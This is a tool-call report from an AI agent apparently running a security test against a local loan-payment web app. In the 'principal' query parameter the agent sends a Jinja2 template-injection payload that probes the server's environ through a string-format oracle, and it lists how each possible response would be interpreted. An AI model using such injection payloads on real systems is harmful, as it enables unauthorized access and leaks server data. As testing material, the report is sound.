# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: environ_set_oracle_check_app_p
- **Call ID**: 3JDNXlxkC1xLvv3PgyJAVWtznjy

## Parameters

Parameter generation took **19.87s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "environ_set_oracle_check_app_path",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "query-params": "principal={%set e='%(environ)s' % request%}{%if ('/app' in e)%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60",
    "redirect-times": 0,
    "timeout": 10,
    "show-request": "no"
  },
  "call_expectations": "~5s; 200 with '149' means /app path found in environ via set+oracle (environ accessible); 200 with '49' means environ stringified OK but /app not in it (environ accessible but no /app path); 500 means %(environ)s % request raises TypeError (Werkzeug version removed __getitem__ on Request); 400 forbidden chars means syntax issue"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set e='%(environ)s' % request%}{%if ('/app' in e)%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (456 bytes):
GET /total_loan_payments?principal=%7B%25set+e%3D%27%25%28environ%29s%27+%25+request%25%7D%7B%25if+%28%27%2Fapp%27+in+e%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 219ns, connect: 258.055µs, server: 13.365497ms, total: 14.732197ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-2504796437.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 05:42:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
